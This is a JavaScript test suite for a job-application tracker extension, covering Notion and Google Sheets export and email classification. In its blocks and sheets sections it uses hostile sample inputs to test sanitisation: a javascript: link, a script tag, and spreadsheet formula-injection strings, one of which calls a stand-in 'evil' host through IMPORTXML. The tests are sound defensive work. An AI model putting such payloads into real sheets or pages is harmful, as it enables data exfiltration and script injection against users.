import { JSDOM } from "jsdom";
import { pathToFileURL, fileURLToPath } from "node:url";
import { readFileSync } from "node:fs";
import path from "node:path";

const EXT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");

// Give the modules a DOM + chrome + fetch before importing them.
const dom = new JSDOM("<!doctype html><body></body>", { url: "https://example.com" });
globalThis.window = dom.window;
globalThis.document = dom.window.document;
globalThis.DOMParser = dom.window.DOMParser;
globalThis.Node = dom.window.Node;

const store = {};
globalThis.chrome = {
  storage: {
    local: {
      get: (keys, cb) => cb(Object.fromEntries((Array.isArray(keys) ? keys : [keys]).map((k) => [k, store[k]]))),
      set: (items, cb) => { Object.assign(store, items); cb && cb(); },
      remove: (keys, cb) => { (Array.isArray(keys) ? keys : [keys]).forEach((k) => delete store[k]); cb && cb(); }
    }
  },
  runtime: { getManifest: () => ({ version: "0.3.0" }) }
};

const notion = await import(pathToFileURL(`${EXT}/lib/notion.js`).href);
const blocks = await import(pathToFileURL(`${EXT}/lib/blocks.js`).href);
const sheets = await import(pathToFileURL(`${EXT}/lib/sheets.js`).href);
// mail-scan.js is a classic content script (see its header), so eval it into a
// jsdom window and read the API off the global instead of importing it.
const mailWindow = new JSDOM("<!doctype html><body></body>", { runScripts: "outside-only" }).window;
mailWindow.eval(readFileSync(`${EXT}/lib/mail-scan.js`, "utf8"));
const mail = mailWindow.__jobTrackerMailScan;
const { PROPERTY_NAMES, DEFAULT_SKILLS, FEATURES } = await import(pathToFileURL(`${EXT}/lib/config.js`).href);

let pass = 0, failed = 0;
const check = (name, cond, detail = "") => {
  if (cond) { pass++; console.log(`  PASS  ${name}`); }
  else { failed++; console.log(`  FAIL  ${name} ${detail}`); }
};

// ---------------------------------------------------------------- blocks
console.log("\n--- blocks.js ---");

const rich = blocks.splitRichText("x".repeat(4500));
check("rich text chunked at 2000", rich.length === 3 && rich[0].text.content.length === 2000, `len=${rich.length}`);

check("comma stripped from select name", blocks.sanitizeSelectName("Berlin, Germany") === "Berlin Germany");
check("select name capped at 100", blocks.sanitizeSelectName("a".repeat(200)).length === 100);

const b = blocks.blocksFromHtml(
  "<h2>About</h2><p>We build <strong>chips</strong>.</p><ul><li>C++</li><li>CUDA</li></ul>"
);
check("h2 -> heading_2", b[0].type === "heading_2");
check("p -> paragraph", b[1].type === "paragraph");
check("bold annotation preserved", b[1].paragraph.rich_text.some((r) => r.annotations.bold));
check("li -> bulleted_list_item", b[2].type === "bulleted_list_item" && b[3].type === "bulleted_list_item");
check("list text correct", b[2].bulleted_list_item.rich_text[0].text.content === "C++");

const evil = blocks.blocksFromHtml('<p><a href="javascript:alert(1)">click</a></p>');
const link = evil[0].paragraph.rich_text[0].text.link;
check("javascript: link rejected", link === null, JSON.stringify(link));

const good = blocks.blocksFromHtml('<p><a href="https://x.com/a">click</a></p>');
check("https link kept", good[0].paragraph.rich_text[0].text.link.url === "https://x.com/a");

const scripted = blocks.blocksFromHtml("<p>ok</p><script>alert(1)</script>");
check("script tag dropped", scripted.length === 1 && scripted[0].type === "paragraph");

// buildJobProperties adapts to schema
const schema = {
  Title: { type: "title" },
  Status: { type: "status" },
  Company: { type: "select" },
  "Application Date": { type: "date" },
  Location: { type: "multi_select" },
  Skills: { type: "multi_select" },
  Salary: { type: "rich_text" },
  URL: { type: "url" }
};
const job = {
  title: "SWE", status: "Interview", company: "Acme, Inc", recruiter: "Bob",
  applicationDate: "2026-07-05", locations: ["Berlin", "Munich"], skills: ["AI"],
  salary: "€90,000", url: "https://jobs.example.com/1"
};
const props = blocks.buildJobProperties(job, PROPERTY_NAMES, schema);
check("title written", props.Title.title[0].text.content === "SWE");
check("status uses status type", props.Status.status.name === "Interview");
check("company comma sanitized", props.Company.select.name === "Acme Inc");
check("recruiter skipped (not in schema)", props.Recruiter === undefined);
check("locations multi_select", props.Location.multi_select.length === 2);
check("url written", props.URL.url === "https://jobs.example.com/1");

const selectSchema = { ...schema, Status: { type: "select" } };
const p2 = blocks.buildJobProperties(job, PROPERTY_NAMES, selectSchema);
check("status falls back to select column", p2.Status.select.name === "Interview");

const sparse = blocks.buildJobProperties(job, PROPERTY_NAMES, { Title: { type: "title" } });
check("only title when schema is bare", Object.keys(sparse).length === 1);

// ---------------------------------------------------------------- notion
console.log("\n--- notion.js ---");

let calls = [];
function stub(handler) {
  calls = [];
  globalThis.fetch = async (url, opts) => {
    calls.push({ url: String(url), method: opts.method || "GET", body: opts.body ? JSON.parse(opts.body) : null, headers: opts.headers });
    return handler(String(url), opts);
  };
}
const ok = (body) => new Response(JSON.stringify(body), { status: 200 });

// createTrackerDatabase happy path
stub(() => ok({ id: "db-1", url: "https://notion.so/db-1", data_sources: [{ id: "ds-1" }] }));
let res = await notion.createTrackerDatabase("tok", "page-1", ["AI"]);
check("createDatabase returns ids", res.databaseId === "db-1" && res.dataSourceId === "ds-1");
check("statusIsSelect false on success", res.statusIsSelect === false);
check("uses initial_data_source", !!calls[0].body.initial_data_source.properties.Title);
check("status options carry group", calls[0].body.initial_data_source.properties.Status.status.options[0].group === "To-do");
check("Notion-Version 2026-03-11", calls[0].headers["Notion-Version"] === "2026-03-11");
check("new database is titled Applications", calls[0].body.title[0].text.content === "Applications");

// No tags (the shipped default) must still build a valid database.
stub(() => ok({ id: "db-3", data_sources: [{ id: "ds-3" }] }));
await notion.createTrackerDatabase("tok", "page-1", DEFAULT_SKILLS);
check("DEFAULT_SKILLS ships empty", Array.isArray(DEFAULT_SKILLS) && DEFAULT_SKILLS.length === 0);
check("empty tags -> Skills column with no options",
  JSON.stringify(calls[0].body.initial_data_source.properties.Skills) === JSON.stringify({ multi_select: { options: [] } }));
stub(() => ok({ id: "db-4", data_sources: [{ id: "ds-4" }] }));
await notion.createTrackerDatabase("tok", "page-1", undefined);
check("missing tag list tolerated", Array.isArray(calls[0].body.initial_data_source.properties.Skills.multi_select.options));
check("FEATURES ship off", FEATURES.mailScan === false && FEATURES.autofill === false);

// status rejected -> falls back to select
let n = 0;
stub(() => {
  n++;
  if (n === 1) return new Response(JSON.stringify({ code: "validation_error", message: "bad status" }), { status: 400 });
  return ok({ id: "db-2", data_sources: [{ id: "ds-2" }] });
});
res = await notion.createTrackerDatabase("tok", "page-1", ["AI"]);
check("falls back to select on 400", res.statusIsSelect === true && res.dataSourceId === "ds-2");
check("retry body used select", calls[1].body.initial_data_source.properties.Status.select !== undefined);

// createJobPage parent shape
stub(() => ok({ id: "page-x", url: "https://notion.so/page-x" }));
await notion.createJobPage("tok", "ds-9", { Title: { title: [] } }, []);
check("page parent is data_source_id", calls[0].body.parent.type === "data_source_id" && calls[0].body.parent.data_source_id === "ds-9");
check("no children key when empty", calls[0].body.children === undefined);

// >100 blocks chunking
const many = Array.from({ length: 250 }, () => ({ object: "block", type: "paragraph", paragraph: { rich_text: [] } }));
stub((url) => ok({ id: "page-y", url: "u" }));
await notion.createJobPage("tok", "ds-9", {}, many);
check("first call caps at 100 children", calls[0].body.children.length === 100);
const appends = calls.filter((c) => c.method === "PATCH" && c.url.includes("/blocks/"));
check("remaining appended in 2 batches", appends.length === 2, `got ${appends.length}`);
check("append batches sized 100 + 50", appends[0].body.children.length === 100 && appends[1].body.children.length === 50);

// error mapping
stub(() => new Response(JSON.stringify({ code: "unauthorized" }), { status: 401 }));
try { await notion.getDataSourceSchema("tok", "ds"); check("401 throws", false); }
catch (e) { check("401 -> human message", /Reconnect your workspace/.test(e.message), e.message); check("401 status attached", e.status === 401); }

stub(() => new Response(JSON.stringify({ code: "object_not_found" }), { status: 404 }));
try { await notion.resolveDataSourceId("tok", "db"); check("404 throws", false); }
catch (e) { check("404 -> human message", /no longer exists/.test(e.message), e.message); }

// 429 retried once then succeeds
n = 0;
stub(() => {
  n++;
  if (n === 1) return new Response(JSON.stringify({ code: "rate_limited" }), { status: 429, headers: { "Retry-After": "0" } });
  return ok({ properties: { Title: { type: "title" } } });
});
const schemaRes = await notion.getDataSourceSchema("tok", "ds");
check("429 retried and recovered", schemaRes.Title.type === "title" && n === 2);

// query endpoint is the data_sources one
stub(() => ok({ results: [] }));
await notion.testConnection("tok", "ds-5");
check("testConnection hits /data_sources/{id}/query", calls[0].url.endsWith("/data_sources/ds-5/query") && calls[0].method === "POST");

// search pagination: the target page must not be lost past page 1
const mkPage = (id) => ({ id, properties: { Name: { type: "title", title: [{ plain_text: id }] } } });
n = 0;
stub(() => {
  n++;
  if (n === 1) return ok({ results: [mkPage("p1")], has_more: true, next_cursor: "cur-1" });
  if (n === 2) return ok({ results: [mkPage("p2")], has_more: true, next_cursor: "cur-2" });
  return ok({ results: [mkPage("target")], has_more: false, next_cursor: null });
});
const pages = await notion.listAccessiblePages("tok");
check("search follows next_cursor to the end", pages.length === 3 && pages[2].id === "target", JSON.stringify(pages.map((p) => p.id)));
check("second call passes start_cursor", calls[1].body.start_cursor === "cur-1");
check("third call passes start_cursor", calls[2].body.start_cursor === "cur-2");
check("first call sends no start_cursor", calls[0].body.start_cursor === undefined);

// runaway workspace must not loop forever
n = 0;
stub(() => { n++; return ok({ results: [mkPage(`p${n}`)], has_more: true, next_cursor: `c${n}` }); });
const capped = await notion.listAccessiblePages("tok");
check("pagination capped at 10 pages", capped.length === 10 && n === 10, `n=${n}`);

// databases search uses the data_source filter and paginates too
n = 0;
stub(() => {
  n++;
  const item = { id: `ds${n}`, parent: { database_id: `db${n}` }, title: [{ plain_text: `T${n}` }] };
  return ok({ results: [item], has_more: n < 2, next_cursor: n < 2 ? "c" : null });
});
const dbs = await notion.listAccessibleDatabases("tok");
check("databases search paginates", dbs.length === 2);
check("databases search filters on data_source", calls[0].body.filter.value === "data_source");
check("dataSourceId + databaseId mapped", dbs[0].dataSourceId === "ds1" && dbs[0].databaseId === "db1");

// ---------------------------------------------------------------- sheets
console.log("\n--- sheets.js ---");

const HEADERS = ["Date Added", "Title", "Company", "Location", "Status", "Salary", "Skills", "Recruiter", "URL", "Description"];

const sheetJob = {
  applicationDate: "2026-07-05",
  title: "SWE",
  company: "Acme",
  locations: ["Berlin", "Munich"],
  status: "Interview",
  salary: "€90,000",
  skills: ["AI", "ML"],
  recruiter: "Bob",
  url: "https://x.com/j/1",
  description: "We build things."
};

let row = sheets.buildRow(sheetJob, HEADERS);
check("row length matches headers", row.length === HEADERS.length);
check("locations joined", row[3] === "Berlin, Munich");
check("skills joined", row[6] === "AI, ML");
check("url written", row[8] === "https://x.com/j/1");

// Formula injection: a job page controls this text.
const evilJob = { ...sheetJob, description: "=IMPORTXML(\"http://evil\",\"//x\")", title: "+1+1", company: "@SUM(A1)", salary: "-5" };
row = sheets.buildRow(evilJob, HEADERS);
check("leading = neutralized", row[9].startsWith("'="), row[9].slice(0, 4));
check("leading + neutralized", row[1].startsWith("'+"), row[1]);
check("leading @ neutralized", row[2].startsWith("'@"), row[2]);
check("leading - neutralized", row[5].startsWith("'-"), row[5]);
check("benign text untouched", sheets.buildRow(sheetJob, HEADERS)[9] === "We build things.");

// Reordered / removed columns must not shift data into the wrong cell.
const custom = ["Company", "Title", "Notes"];
row = sheets.buildRow(sheetJob, custom);
check("follows user column order", row[0] === "Acme" && row[1] === "SWE");
check("unknown column gets empty cell", row[2] === "");

// Oversized cell must be truncated, not rejected by Google.
const huge = { ...sheetJob, description: "x".repeat(60000) };
row = sheets.buildRow(huge, HEADERS);
check("oversized cell truncated under 50k", row[9].length <= 45000, `len=${row[9].length}`);

// API shapes
stub(() => ok({ spreadsheetId: "ss-1", spreadsheetUrl: "https://docs.google.com/x" }));
const created = await sheets.createTracker("tok");
check("createTracker returns id + url", created.spreadsheetId === "ss-1" && created.tab === "Applications");
check("new spreadsheet is titled Application Tracker", calls[0].body.properties.title === "Application Tracker");
check("create freezes header row", calls[0].body.sheets[0].properties.gridProperties.frozenRowCount === 1);
check("create writes bold header", calls[0].body.sheets[0].data[0].rowData[0].values[0].userEnteredFormat.textFormat.bold === true);

stub(() => ok({ updates: { updatedRange: "Applications!A2:J2" } }));
await sheets.appendRow("tok", "ss-1", "Applications", ["a", "b"]);
check("append uses RAW (never parses formulas)", calls[0].url.includes("valueInputOption=RAW"));
check("append never USER_ENTERED", !calls[0].url.includes("USER_ENTERED"));
check("append inserts rows", calls[0].url.includes("insertDataOption=INSERT_ROWS"));
check("append targets the tab", decodeURIComponent(calls[0].url).includes("Applications!A1:append"));

stub(() => ok({ values: [["Date Added", "Title"]] }));
const hdrs = await sheets.getHeaders("tok", "ss-1", "Applications");
check("getHeaders reads row 1", hdrs[1] === "Title" && decodeURIComponent(calls[0].url).includes("Applications!1:1"));

stub(() => ok({ values: [] }));
try { await sheets.getHeaders("tok", "ss-1"); check("empty header row throws", false); }
catch (e) { check("empty header row throws", /no header row/.test(e.message)); }

stub(() => ok({ files: [{ id: "a", name: "Application Tracker" }] }));
const trackers = await sheets.listTrackers("tok");
check("listTrackers maps files", trackers[0].id === "a");
// URLSearchParams encodes spaces as '+', which decodeURIComponent leaves alone.
const driveQuery = new URL(calls[0].url).searchParams.get("q");
check("listTrackers filters spreadsheets, not trashed",
  driveQuery === "mimeType='application/vnd.google-apps.spreadsheet' and trashed=false", driveQuery);

stub(() => ok({ sheets: [{ properties: { title: "Sheet1" } }] }));
const tab = await sheets.resolveTab("tok", "ss-1");
check("resolveTab falls back to first tab", tab === "Sheet1");

stub(() => ok({ sheets: [{ properties: { title: "X" } }, { properties: { title: "Applications" } }] }));
check("resolveTab prefers Applications", (await sheets.resolveTab("tok", "ss-1")) === "Applications");

stub(() => new Response(JSON.stringify({ error: { message: "bad" } }), { status: 401 }));
try { await sheets.getHeaders("tok", "ss-1"); check("401 throws", false); }
catch (e) { check("401 flags needsReconnect", e.needsReconnect === true && /Reconnect/.test(e.message)); }

n = 0;
stub(() => { n++; if (n === 1) return new Response(JSON.stringify({}), { status: 429 }); return ok({ values: [["Title"]] }); });
const retried = await sheets.getHeaders("tok", "ss-1");
check("429 retried and recovered", retried[0] === "Title" && n === 2);

// ---- sheets status update ----
console.log("\n--- sheets status update ---");
check("columnLetter 0 -> A", sheets.columnLetter(0) === "A");
check("columnLetter 4 -> E", sheets.columnLetter(4) === "E");
check("columnLetter 26 -> AA", sheets.columnLetter(26) === "AA");

const shHeaders = ["Date Added", "Title", "Company", "Location", "Status"];
// Company is column C (index 2). Rows: header + 3 data rows.
stub(() => ok({ values: [["Company"], ["Acme"], ["Globex"], ["Acme"]] }));
let rowNo = await sheets.findLatestRowByCompany("tok", "ss", "Applications", shHeaders, "Acme");
check("finds LAST matching company row", rowNo === 4, `got ${rowNo}`);
check("queries the company column (C)", decodeURIComponent(calls[0].url).includes("Applications!C:C"));

stub(() => ok({ values: [["Company"], ["Globex"]] }));
check("no match -> row 0", (await sheets.findLatestRowByCompany("tok","ss","Applications",shHeaders,"Acme")) === 0);

stub(() => ok({}));
await sheets.updateRowStatus("tok", "ss", "Applications", shHeaders, 4, "Rejected");
check("status update targets E4", decodeURIComponent(calls[0].url).includes("Applications!E4"));
check("status update uses PUT", calls[0].method === "PUT");
check("status update uses RAW", calls[0].url.includes("valueInputOption=RAW"));
check("status value written", calls[0].body.values[0][0] === "Rejected");

// listApplicationRows: the pre-scan sync, Sheets flavour
stub(() =>
  ok({
    values: [
      ["2026-07-01", "SWE", "Acme", "Berlin", "Submitted"],
      ["", "", "", "", ""],
      ["2026-07-10", "Nurse", "Globex", "", "Interview"]
    ]
  })
);
const shRows = await sheets.listApplicationRows("tok", "ss", "Applications", shHeaders);
check("sheet rows without a company skipped", shRows.length === 2);
check("sheet rows newest first", shRows[0].company === "Globex" && shRows[0].ref === 4);
check(
  "sheet row fields mapped with 1-based ref",
  shRows[1].company === "Acme" &&
    shRows[1].title === "SWE" &&
    shRows[1].status === "Submitted" &&
    shRows[1].ref === 2
);
check("sheet listing reads from A2", decodeURIComponent(calls[0].url).includes("Applications!A2:E"));

// rowStillMatchesCompany: the guard against writing into a re-sorted sheet
stub(() => ok({ values: [["Acme"]] }));
check("row verify: same company passes", (await sheets.rowStillMatchesCompany("tok", "ss", "Applications", shHeaders, 12, "acme")) === true);
check("row verify reads the company cell", decodeURIComponent(calls[0].url).includes("Applications!C12"));
stub(() => ok({ values: [["Globex"]] }));
check("row verify: different company fails", (await sheets.rowStillMatchesCompany("tok", "ss", "Applications", shHeaders, 12, "Acme")) === false);
stub(() => ok({}));
check("row verify: deleted/empty row fails", (await sheets.rowStillMatchesCompany("tok", "ss", "Applications", shHeaders, 99, "Acme")) === false);

// ---- notion status update ----
console.log("\n--- notion status update ---");
const nSchema = { Status: { type: "status" }, Company: { type: "select" } };
stub(() => ok({ id: "page-1" }));
await notion.updatePageStatus("tok", "page-1", "Interview", nSchema);
check("notion status PATCHes the page", calls[0].method === "PATCH" && calls[0].url.endsWith("/pages/page-1"));
check("notion status uses status type", calls[0].body.properties.Status.status.name === "Interview");

const nSelectSchema = { Status: { type: "select" }, Company: { type: "select" } };
stub(() => ok({ id: "page-1" }));
await notion.updatePageStatus("tok", "page-1", "Interview", nSelectSchema);
check("notion status falls back to select", calls[0].body.properties.Status.select.name === "Interview");

stub(() => ok({ results: [{ id: "page-9" }] }));
const found = await notion.findLatestPageByCompany("tok", "ds", "Acme", nSchema);
check("find page returns id", found === "page-9");
check("find page filters + sorts by created_time desc",
  calls[0].body.filter.select.equals === "Acme" &&
  calls[0].body.sorts[0].direction === "descending");

stub(() => ok({ results: [] }));
check("find page: none -> null", (await notion.findLatestPageByCompany("tok","ds","Nobody",nSchema)) === null);

// listApplications: the pre-scan sync that makes the tracker ground truth
const nPage = (id, title, company, status, created) => ({
  id,
  created_time: created,
  properties: {
    Title: { type: "title", title: [{ plain_text: title }] },
    Company: { type: "select", select: { name: company } },
    Status: { type: "status", status: { name: status } }
  }
});
stub((url, opts) => {
  const body = JSON.parse(opts.body);
  if (!body.start_cursor) {
    return ok({
      results: [nPage("p1", "SWE", "Acme", "Submitted", "2026-07-01T00:00:00Z")],
      has_more: true,
      next_cursor: "c2"
    });
  }
  return ok({
    results: [nPage("p2", "Nurse", "Globex", "Interview", "2026-06-01T00:00:00Z")],
    has_more: false
  });
});
const listed = await notion.listApplications("tok", "ds", nSchema);
check(
  "listApplications paginates through the cursor",
  listed.length === 2 && calls.length === 2 && calls[1].body.start_cursor === "c2"
);
check(
  "listApplications maps page fields",
  listed[0].ref === "p1" &&
    listed[0].title === "SWE" &&
    listed[0].company === "Acme" &&
    listed[0].status === "Submitted" &&
    listed[0].savedAt === Date.parse("2026-07-01T00:00:00Z")
);
check("listApplications queries newest first", calls[0].body.sorts[0].direction === "descending");

const rtPage = {
  id: "p3",
  created_time: "2026-05-01T00:00:00Z",
  properties: {
    Title: { type: "title", title: [{ plain_text: "PM" }] },
    Company: { type: "rich_text", rich_text: [{ plain_text: "Initech" }] },
    Status: { type: "select", select: { name: "Submitted" } }
  }
};
stub(() => ok({ results: [rtPage], has_more: false }));
const rtListed = await notion.listApplications("tok", "ds", nSchema);
check(
  "listApplications reads rich_text company and select status",
  rtListed[0].company === "Initech" && rtListed[0].status === "Submitted"
);

// ---- mail scanner ----
console.log("\n--- mail-scan.js ---");
check("normalize umlaut -> ae/oe/ue", mail.normalize("Vorstellungsgespräch für Bürokraft") === "vorstellungsgespraech fuer buerokraft");
check("normalize strips accents", mail.normalize("café") === "cafe");
check("companyTokens drops GmbH", JSON.stringify(mail.companyTokens("Acme GmbH")) === JSON.stringify(["acme"]));

const cl = (email) => mail.classify(email);
check("EN rejection", cl({ subject: "Application", snippet: "we regret to inform you we are not moving forward" }) === "Rejected");
check("DE rejection umlaut", cl({ subject: "Bewerbung", snippet: "leider können wir Sie nicht berücksichtigen" }) === "Rejected");
check("interview", cl({ subject: "We'd like to invite you to an interview", snippet: "" }) === "Interview");
check("offer", cl({ subject: "News", snippet: "we are pleased to offer you the role" }) === "Offer");
check("rejection beats interview", cl({ subject: "Interview update", snippet: "after your interview, we are not moving forward" }) === "Rejected");
check("newsletter -> null", cl({ subject: "5 new jobs", snippet: "unfortunately you missed our webinar" }) === null);
// Real Wayve rejection, field-reported: no "unfortunately"/"regret" anywhere,
// curly apostrophe in "won’t". normalize() must still land the phrase.
check(
  "soft-language rejection (sorry to share / won’t be moving forward)",
  cl({
    subject: "Thank-you for your interest in Wayve",
    snippet: "we're sorry to share that we won’t be moving forward to the next stage on this occasion"
  }) === "Rejected"
);
// Real Magazino rejection, field-reported: corporate-polite register with no
// sorry/unfortunately/regret at all.
check(
  "polite rejection (unable to consider / all the best in your future)",
  cl({
    subject: "Your application @Magazino",
    snippet:
      "we are unable to consider your application further in our process as we have applicants who fit our requirement profile even better"
  }) === "Rejected"
);
check(
  "interview invite closing with well-wishes is not a rejection",
  cl({
    subject: "Next steps",
    snippet: "we would like to invite you to an interview. We wish you all the best!"
  }) === "Interview"
);

const mc = (from, subject, company) => mail.matchesCompany({ from, fromName: "", subject, snippet: "" }, company);
check("match own domain", mc("hr@acme.com", "Update", "Acme") === true);
check("match careers subdomain", mc("no-reply@jobs.acme.com", "Update", "Acme") === true);
check("match acme.co.uk", mc("hr@acme.co.uk", "Update", "Acme") === true);
check("no match on shared ATS domain without name", mc("no-reply@greenhouse.io", "Your application", "Acme") === false);
check("match shared ATS domain WITH name in subject", mc("no-reply@greenhouse.io", "Acme — update", "Acme") === true);
check("no match unrelated", mc("hr@globex.com", "Update", "Acme") === false);

// Relaxed matching: generic filler words in the tracked name are excused —
// requiring every word of "Google Germany GmbH" missed real rejections.
// But relaxed rules only consult subject + sender name, never the (possibly
// 4000-char) snippet, and lone words must not be everyday vocabulary.
check("generic word in name excused", mc("no-reply@greenhouse.io", "Update from Google", "Google Germany GmbH") === true);
check("generic word alone does not match", mc("no-reply@greenhouse.io", "Thank you for applying", "Applied Intuition") === false);
check("distinctive word satisfies", mc("no-reply@greenhouse.io", "Applied Intuition team update", "Applied Intuition") === true);
check("leading name-word in subject matches", mc("no-reply@greenhouse.io", "Your Siemens application", "Siemens Energy") === true);
check("trailing name-word alone does not", mc("no-reply@greenhouse.io", "energy market news", "Siemens Energy") === false);
check("all-generic name needs all its words", mc("no-reply@greenhouse.io", "Digital Solutions update", "Digital Solutions GmbH") === true);
check("half of an all-generic name is not enough", mc("no-reply@greenhouse.io", "digital newsletter", "Digital Solutions GmbH") === false);
check("lone short common word never matches", mc("hr@somewhere.com", "please confirm your bank details", "Deutsche Bank") === false);
check("deutsche bank matches its own domain", mc("careers@deutsche-bank.de", "Update", "Deutsche Bank") === true);
check("full name in body still matches", mail.matchesCompany({ from: "no-reply@greenhouse.io", fromName: "", subject: "Your application", snippet: "Thank you for applying to Deutsche Bank" }, "Deutsche Bank") === true);
check(
  "body cannot satisfy a lone-word match",
  mail.matchesCompany(
    { from: "no-reply@greenhouse.io", fromName: "", subject: "Your application", snippet: "join google today and other long body text" },
    "Google Germany GmbH"
  ) === false
);
check(
  "sender name can satisfy a lone distinctive word",
  mail.matchesCompany(
    { from: "no-reply@greenhouse.io", fromName: "Google Careers", subject: "Your application", snippet: "" },
    "Google Germany GmbH"
  ) === true
);
check(
  "recruiter first name does not light up an agency",
  mail.matchesCompany(
    { from: "no-reply@greenhouse.io", fromName: "Robert Miller", subject: "Your application", snippet: "" },
    "Robert Half"
  ) === false
);
check("face-to-face does not match The North Face", mc("hr@acme.com", "invitation to a face-to-face interview", "The North Face") === false);
check(
  "german inflection excused like its base form",
  mail.matchesCompany(
    { from: "karriere@jobs.example.de", fromName: "", subject: "Absage deutscher Vertrieb", snippet: "" },
    "Deutscher Ring"
  ) === false
);

const apps = [
  { id: "1", company: "Acme GmbH", title: "Nurse", savedAt: 100, status: "Submitted" },
  { id: "2", company: "Acme GmbH", title: "Nurse 2", savedAt: 200, status: "Submitted" },
  { id: "3", company: "Globex", title: "Driver", savedAt: 150, status: "Rejected" }
];
const sug = mail.suggestUpdate({ from: "hr@acme.de", subject: "Absage", snippet: "leider..." }, apps);
check("suggest newest matching application", sug && sug.applicationId === "2" && sug.outcome === "Rejected");
check("suggest never reopens terminal status", mail.suggestUpdate({ from: "hr@globex.com", subject: "x", snippet: "we regret to inform you" }, apps) === null);
check("suggest null when no outcome", mail.suggestUpdate({ from: "a@b.com", subject: "hi", snippet: "nothing here" }, apps) === null);

// Bulk-scan helpers
const queries = mail.buildScanQueries();
check("two scan searches (rejections, offers)", queries.length === 2);
check("queries are date-bounded", queries.every((entry) => entry.q.includes("newer_than:6m")));
check(
  "rejection search uses broad words, both languages",
  /unfortunately/.test(queries[0].q) && /regret/.test(queries[0].q) && /leider/.test(queries[0].q)
);
check(
  "rejection search catches soft language (sorry / on this occasion)",
  /sorry/.test(queries[0].q) && /on this occasion/.test(queries[0].q)
);
check("rejection search carries Rejected outcome", queries[0].outcome === "Rejected");
check("offer search carries Offer outcome", queries[1].outcome === "Offer");
check("searches carry human labels", queries.every((entry) => typeof entry.label === "string" && entry.label.length > 0));

// matchApplications: the inline-badge lookup. No verdicts — the human sees
// the full email; the extension only knows what was tracked.
const bulkApps = [
  { id: "1", company: "Acme GmbH", title: "Backend Engineer", savedAt: 100, status: "Submitted" },
  { id: "2", company: "Acme GmbH", title: "Data Analyst", savedAt: 200, status: "Submitted" },
  { id: "3", company: "Globex", title: "Nurse", savedAt: 150, status: "Submitted" },
  { id: "4", company: "Acme GmbH", title: "Old Role", savedAt: 50, status: "Rejected" }
];

// Neutral subject (the normal case — rejections rarely say so up front):
// every open position at the matched company is offered; the user picks.
const neutralMatches = mail.matchApplications(
  { from: "careers@acme.de", subject: "Your application at Acme", snippet: "Thank you for your interest" },
  bulkApps
);
check("neutral subject: all open positions at the company", neutralMatches.length === 2);
check("terminal applications never offered", !neutralMatches.some((a) => a.id === "4"));
check("newest first", neutralMatches[0].id === "2");

// When the row names the position, only that one comes back.
const titledMatches = mail.matchApplications(
  { from: "careers@acme.de", subject: "Your Data Analyst application", snippet: "" },
  bulkApps
);
check("title named: only that position", titledMatches.length === 1 && titledMatches[0].id === "2");

check(
  "no company match: empty",
  mail.matchApplications({ from: "news@jobs-weekly.com", subject: "Openings", snippet: "unfortunately" }, bulkApps).length === 0
);
check(
  "substring company match rejected",
  mail.matchApplications({ from: "hr@unrelated.com", subject: "Acmeta digest", snippet: "unfortunately" }, bulkApps).length === 0
);
check("empty input tolerated", mail.matchApplications({ from: "", subject: "", snippet: "" }, []).length === 0);

console.log(`\n${pass} passed, ${failed} failed\n`);
process.exit(failed ? 1 : 0);
